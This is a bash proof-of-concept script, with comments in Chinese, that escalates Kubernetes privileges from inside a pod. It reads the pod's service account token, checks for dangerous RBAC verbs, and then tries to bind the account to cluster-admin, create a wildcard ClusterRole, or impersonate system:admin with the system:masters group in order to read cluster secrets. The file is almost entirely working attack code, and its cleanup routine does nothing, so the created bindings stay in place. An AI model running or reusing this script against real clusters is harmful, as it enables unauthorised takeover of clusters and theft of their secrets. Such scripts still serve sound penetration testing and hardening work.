#!/bin/bash
# =============================================================================
# PoC: RBAC 权限提升
# 场景: SA Token 拥有 escalate/impersonate/bind 等危险权限
# 原理: 通过 RBAC 配置缺陷提升到 cluster-admin 或更高权限
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./rbac-escalation.sh

set -euo pipefail

SA_DIR="/var/run/secrets/kubernetes.io/serviceaccount"
TOKEN_FILE="$SA_DIR/token"
CA_CERT="$SA_DIR/ca.crt"
KUBE_API="${KUBERNETES_SERVICE_HOST:-kubernetes.default.svc}:${KUBERNETES_SERVICE_PORT:-443}"
PROOF_FILE="/tmp/rbac-escalation-proof"
CLEANUP_DONE=0

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
}
trap cleanup EXIT INT TERM

# ==================== K8s API 封装 ====================
k8s_api() {
    local method="$1"
    local endpoint="$2"
    local data="${3:-}"
    local token=""

    [[ -f "$TOKEN_FILE" ]] && token=$(cat "$TOKEN_FILE")

    local args=(
        -sk
        -X "$method"
        -H "Authorization: Bearer $token"
        -H "Accept: application/json"
        --connect-timeout 10
        --max-time 30
    )
    [[ -f "$CA_CERT" ]] && args+=(--cacert "$CA_CERT")
    [[ -n "$data" ]] && args+=(-H "Content-Type: application/json" -d "$data")

    curl "${args[@]}" "https://${KUBE_API}${endpoint}" 2>/dev/null
}

# ==================== 检查当前权限 ====================
check_current_permissions() {
    log_info "检查当前 SA 的权限..."

    local sa_name
    sa_name=$(cat "$SA_DIR/token" 2>/dev/null | python3 -c "
import sys, json, base64
token = sys.stdin.read().strip()
try:
    payload = token.split('.')[1]
    # 添加 padding
    payload += '=' * (4 - len(payload) % 4)
    data = json.loads(base64.b64decode(payload))
    print(data.get('kubernetes.io', {}).get('serviceaccount', {}).get('name', 'unknown'))
except:
    print('unknown')
" 2>/dev/null || echo "unknown")

    log_info "当前 SA: $sa_name"

    # 获取 SA 的 ClusterRoleBinding
    log_info "查找 SA 绑定的 ClusterRole..."
    local bindings
    bindings=$(k8s_api GET "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings")

    if [[ -n "$bindings" ]] && [[ "$bindings" != *"Unauthorized"* ]]; then
        echo "$bindings" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for item in data.get('items', []):
    name = item['metadata']['name']
    for sub in item.get('subjects', []):
        if sub.get('kind') == 'ServiceAccount':
            sa = sub.get('name', '')
            ns = sub.get('namespace', '')
            role_ref = item.get('roleRef', {}).get('name', '')
            print(f'  ClusterRoleBinding: {name} -> {role_ref} (SA: {ns}/{sa})')
" 2>/dev/null

        # 查找绑定到当前 SA 的 ClusterRole
        echo "$bindings" | python3 -c "
import sys, json
sa = '$sa_name'
ns = '$(cat "$SA_DIR/namespace" 2>/dev/null || echo default)'
data = json.load(sys.stdin)
for item in data.get('items', []):
    for sub in item.get('subjects', []):
        if sub.get('kind') == 'ServiceAccount' and sub.get('name') == sa:
            role = item.get('roleRef', {}).get('name', '')
            print(f'[+] 当前绑定: {role}')
" 2>/dev/null
    fi
}

# ==================== 检查危险权限 ====================
check_dangerous_permissions() {
    log_info "检查危险权限..."

    local ns
    ns=$(cat "$SA_DIR/namespace" 2>/dev/null || echo "default")
    local dangerous_perms=()

    # 检查 escalate 权限
    local escalate_check
    escalate_check=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" '{
        "apiVersion": "authorization.k8s.io/v1",
        "kind": "SelfSubjectAccessReview",
        "spec": {
            "resourceAttributes": {
                "verb": "escalate",
                "resource": "clusterroles",
                "group": "rbac.authorization.k8s.io"
            }
        }
    }')
    if echo "$escalate_check" | python3 -c "import sys,json; exit(0 if json.load(sys.stdin).get('status',{}).get('allowed') else 1)" 2>/dev/null; then
        log_ok "拥有 escalate clusterroles 权限!"
        dangerous_perms+=("escalate:clusterroles")
    fi

    # 检查 impersonate 权限
    local impersonate_check
    impersonate_check=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" '{
        "apiVersion": "authorization.k8s.io/v1",
        "kind": "SelfSubjectAccessReview",
        "spec": {
            "resourceAttributes": {
                "verb": "impersonate",
                "resource": "users",
                "group": ""
            }
        }
    }')
    if echo "$impersonate_check" | python3 -c "import sys,json; exit(0 if json.load(sys.stdin).get('status',{}).get('allowed') else 1)" 2>/dev/null; then
        log_ok "拥有 impersonate users 权限!"
        dangerous_perms+=("impersonate:users")
    fi

    # 检查 bind 权限
    local bind_check
    bind_check=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" '{
        "apiVersion": "authorization.k8s.io/v1",
        "kind": "SelfSubjectAccessReview",
        "spec": {
            "resourceAttributes": {
                "verb": "bind",
                "resource": "clusterroles",
                "group": "rbac.authorization.k8s.io"
            }
        }
    }')
    if echo "$bind_check" | python3 -c "import sys,json; exit(0 if json.load(sys.stdin).get('status',{}).get('allowed') else 1)" 2>/dev/null; then
        log_ok "拥有 bind clusterroles 权限!"
        dangerous_perms+=("bind:clusterroles")
    fi

    # 检查 create pods 权限
    local create_pods
    create_pods=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" '{
        "apiVersion": "authorization.k8s.io/v1",
        "kind": "SelfSubjectAccessReview",
        "spec": {
            "resourceAttributes": {
                "verb": "create",
                "resource": "pods",
                "namespace": "'$ns'"
            }
        }
    }')
    if echo "$create_pods" | python3 -c "import sys,json; exit(0 if json.load(sys.stdin).get('status',{}).get('allowed') else 1)" 2>/dev/null; then
        log_ok "拥有 create pods 权限"
        dangerous_perms+=("create:pods")
    fi

    # 检查 wildcard
    local wildcard_check
    wildcard_check=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" '{
        "apiVersion": "authorization.k8s.io/v1",
        "kind": "SelfSubjectAccessReview",
        "spec": {
            "resourceAttributes": {
                "verb": "*",
                "resource": "*",
                "group": "*"
            }
        }
    }')
    if echo "$wildcard_check" | python3 -c "import sys,json; exit(0 if json.load(sys.stdin).get('status',{}).get('allowed') else 1)" 2>/dev/null; then
        log_ok "拥有通配符权限 (可能是 cluster-admin)!"
        dangerous_perms+=("wildcard")
    fi

    # 检查 secrets 权限
    local secrets_check
    secrets_check=$(k8s_api POST "/apis/authorization.k8s.io/v1/selfsubjectaccessreviews" '{
        "apiVersion": "authorization.k8s.io/v1",
        "kind": "SelfSubjectAccessReview",
        "spec": {
            "resourceAttributes": {
                "verb": "get",
                "resource": "secrets",
                "namespace": "'$ns'"
            }
        }
    }')
    if echo "$secrets_check" | python3 -c "import sys,json; exit(0 if json.load(sys.stdin).get('status',{}).get('allowed') else 1)" 2>/dev/null; then
        log_ok "拥有 get secrets 权限"
        dangerous_perms+=("get:secrets")
    fi

    echo "${dangerous_perms[@]}"
}

# ==================== 提权方法1: 创建 ClusterRoleBinding ====================
method_bind_cluster_admin() {
    log_info "方法1: 绑定到 cluster-admin..."

    local ns
    ns=$(cat "$SA_DIR/namespace" 2>/dev/null || echo "default")
    local sa_name
    sa_name=$(cat "$SA_DIR/token" 2>/dev/null | python3 -c "
import sys, json, base64
token = sys.stdin.read().strip()
try:
    payload = token.split('.')[1]
    payload += '=' * (4 - len(payload) % 4)
    data = json.loads(base64.b64decode(payload))
    print(data.get('kubernetes.io', {}).get('serviceaccount', {}).get('name', 'default'))
except:
    print('default')
" 2>/dev/null || echo "default")

    local binding_name="escape-binding-$$"

    local crb_config
    read -r -d '' crb_config <<EOJSON || true
{
    "apiVersion": "rbac.authorization.k8s.io/v1",
    "kind": "ClusterRoleBinding",
    "metadata": {
        "name": "$binding_name",
        "labels": {"escape": "poc"}
    },
    "roleRef": {
        "apiGroup": "rbac.authorization.k8s.io",
        "kind": "ClusterRole",
        "name": "cluster-admin"
    },
    "subjects": [{
        "kind": "ServiceAccount",
        "name": "$sa_name",
        "namespace": "$ns"
    }]
}
EOJSON

    log_info "创建 ClusterRoleBinding: $binding_name -> cluster-admin"
    local result
    result=$(k8s_api POST "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings" "$crb_config")

    if echo "$result" | grep -q '"kind":"ClusterRoleBinding"'; then
        log_ok "ClusterRoleBinding 创建成功!"
        echo "RBAC 提权成功: 绑定到 cluster-admin" > "$PROOF_FILE"

        # 验证新权限
        log_info "验证新权限..."
        local test_secrets
        test_secrets=$(k8s_api GET "/api/v1/secrets")
        if [[ -n "$test_secrets" ]] && [[ "$test_secrets" != *"Unauthorized"* ]]; then
            log_ok "已成功获取集群所有 Secrets 访问权限!"
        fi

        return 0
    else
        log_warn "创建失败: $(echo "$result" | head -c 200)"
        return 1
    fi
}

# ==================== 提权方法2: 创建新的 ClusterRole ====================
method_create_clusterrole() {
    log_info "方法2: 创建特权 ClusterRole..."

    local cr_name="escape-role-$$"

    local cr_config
    read -r -d '' cr_config <<EOJSON || true
{
    "apiVersion": "rbac.authorization.k8s.io/v1",
    "kind": "ClusterRole",
    "metadata": {
        "name": "$cr_name",
        "labels": {"escape": "poc"}
    },
    "rules": [{
        "apiGroups": ["*"],
        "resources": ["*"],
        "verbs": ["*"]
    }]
}
EOJSON

    log_info "创建 ClusterRole: $cr_name"
    local result
    result=$(k8s_api POST "/apis/rbac.authorization.k8s.io/v1/clusterroles" "$cr_config")

    if echo "$result" | grep -q '"kind":"ClusterRole"'; then
        log_ok "ClusterRole 创建成功!"
        return 0
    fi

    log_warn "创建 ClusterRole 失败"
    return 1
}

# ==================== 提权方法3: Impersonation ====================
method_impersonation() {
    log_info "方法3: 使用 Impersonation 提权..."

    # 尝试冒充 system:admin
    local result
    result=$(k8s_api GET "/api/v1/namespaces/default/secrets" "" 2>/dev/null)

    # 添加 impersonation 头
    local token
    [[ -f "$TOKEN_FILE" ]] && token=$(cat "$TOKEN_FILE")

    local impersonate_result
    impersonate_result=$(curl -sk \
        -H "Authorization: Bearer $token" \
        -H "Impersonate-User: system:admin" \
        -H "Impersonate-Group: system:masters" \
        --cacert "$CA_CERT" \
        "https://${KUBE_API}/api/v1/namespaces/default/secrets" 2>/dev/null)

    if [[ -n "$impersonate_result" ]] && echo "$impersonate_result" | grep -q '"items"'; then
        log_ok "Impersonation 成功!"
        echo "RBAC 提权成功: impersonation" > "$PROOF_FILE"
        return 0
    fi

    log_warn "Impersonation 失败"
    return 1
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " RBAC 权限提升 PoC"
    echo "============================================="
    echo ""

    # 检查 SA Token
    if [[ ! -f "$TOKEN_FILE" ]]; then
        log_error "未找到 SA Token，不在 K8s Pod 中"
        exit 1
    fi

    # 检查当前权限
    check_current_permissions

    # 检查危险权限
    log_info "检查危险权限..."
    check_dangerous_permissions

    echo ""
    log_info "尝试提权方法..."

    # 尝试各种提权方法
    if method_bind_cluster_admin; then
        log_ok "RBAC 提权成功! (ClusterRoleBinding)"
    elif method_create_clusterrole; then
        log_ok "RBAC 提权部分成功 (ClusterRole 创建)"
    elif method_impersonation; then
        log_ok "RBAC 提权成功! (Impersonation)"
    else
        log_warn "所有提权方法均失败"
        log_info "可能原因:"
        log_info "  1. SA 权限不足以创建 ClusterRoleBinding"
        log_info "  2. 需要额外的 RBAC 配置缺陷"
        log_info "  3. 检查是否有 namespace 级别的角色可利用"
    fi

    echo ""
    log_info "PoC 执行完毕"
}

main "$@"
